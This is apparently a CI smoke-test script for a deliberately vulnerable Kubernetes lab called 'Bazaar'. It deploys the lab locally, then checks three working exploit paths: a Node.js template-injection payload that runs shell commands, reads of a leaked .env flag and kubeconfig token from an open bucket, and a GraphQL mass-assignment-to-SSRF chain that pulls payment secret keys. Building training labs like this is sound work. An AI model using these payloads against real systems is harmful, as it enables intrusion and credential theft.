#!/usr/bin/env bash
# Bazaar smoke test: isolated kind cluster -> deploy -> prove all THREE paths
# plus convergence on the crown jewel -> destroy. Source of truth for CI.
# Requires: docker, kind, kubectl, helm, node18+, jq.
set -euo pipefail

CLUSTER="${CLUSTER:-bazaar-smoke}"
NS="${NS:-bazaar}"
REG="${REG:-bazaar-lab}"
STORE="${STORE:-http://127.0.0.1:30080}"
VENDOR="${VENDOR:-http://127.0.0.1:30081}"
ASSETS="${ASSETS:-http://127.0.0.1:30082}"
BUCKET="${BUCKET:-bazaar-assets}"
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"

cleanup() { kind delete cluster --name "$CLUSTER" >/dev/null 2>&1 || true; }
trap cleanup EXIT

echo "==> create isolated kind cluster"
kind create cluster --name "$CLUSTER" --config "$ROOT/orchestrator/kind-config.yaml" --wait 90s

echo "==> build + load images"
for s in payments storefront vendor-api; do docker build -q -t "$REG/$s:latest" "$ROOT/app/$s" >/dev/null; done
kind load docker-image "$REG/payments:latest" "$REG/storefront:latest" "$REG/vendor-api:latest" --name "$CLUSTER"

echo "==> helm install"
helm install bazaar "$ROOT/chart" -n "$NS" --create-namespace --set registry="$REG"
kubectl -n "$NS" rollout status deploy/storefront --timeout=120s
kubectl -n "$NS" rollout status deploy/vendor-api --timeout=120s
kubectl -n "$NS" rollout status deploy/payments  --timeout=120s
kubectl -n "$NS" rollout status deploy/minio      --timeout=120s
kubectl -n "$NS" wait --for=condition=complete job/assets-seed --timeout=120s

echo "==> invariants (all three paths exploitable)"
STOREFRONT_URL="$STORE" VENDOR_URL="$VENDOR" ASSETS_URL="$ASSETS" LAB_NAMESPACE="$NS" \
  npx --yes ts-node "$ROOT/orchestrator/checker.ts" invariants

echo "==> Path A: SSTI -> RCE"
cat > /tmp/bazaar-ssti.json <<'JSON'
{"template":"{{range.constructor(\"return global.process.mainModule.require('child_process').execSync('id').toString()\")()}}"}
JSON
curl -fsS -X POST "$STORE/seller/pwn/theme" -H 'content-type: application/json' --data @/tmp/bazaar-ssti.json >/dev/null
curl -fsS "$STORE/store/pwn" | grep -q "uid=" && echo "  ok: Path A RCE"

echo "==> Path B: anonymous bucket -> leaked kubeconfig + flag"
curl -fsS "$ASSETS/$BUCKET/ci/.env" | grep -q "BAZAAR{" && echo "  ok: Path B flag leaked"
curl -fsS "$ASSETS/$BUCKET/ci/kubeconfig" | grep -q "token:" && echo "  ok: Path B kubeconfig leaked"

echo "==> Path C: mass assignment -> admin -> SSRF -> crown jewel"
curl -fsS -X POST "$VENDOR/graphql" -H 'content-type: application/json' \
  -d '{"query":"mutation{register(email:\"a@b.c\",password:\"p\")}"}' >/dev/null
TOK=$(curl -fsS -X POST "$VENDOR/graphql" -H 'content-type: application/json' \
  -d '{"query":"mutation{login(email:\"a@b.c\",password:\"p\")}"}' | jq -r .data.login)
curl -fsS -X POST "$VENDOR/graphql" -H 'content-type: application/json' -H "x-token: $TOK" \
  -d '{"query":"mutation{updateProfile(patch:\"{\\\"isPlatformAdmin\\\":true}\"){isPlatformAdmin}}"}' >/dev/null
JEWEL=$(curl -fsS -X POST "$VENDOR/graphql" -H 'content-type: application/json' -H "x-token: $TOK" \
  -d '{"query":"{diagnostics(url:\"http://payments:7000/internal/keys\")}"}' | jq -r .data.diagnostics)
echo "$JEWEL" | grep -q "sk_live_" && echo "  ok: Path C reached crown jewel via SSRF"

echo "==> SMOKE TEST PASSED"
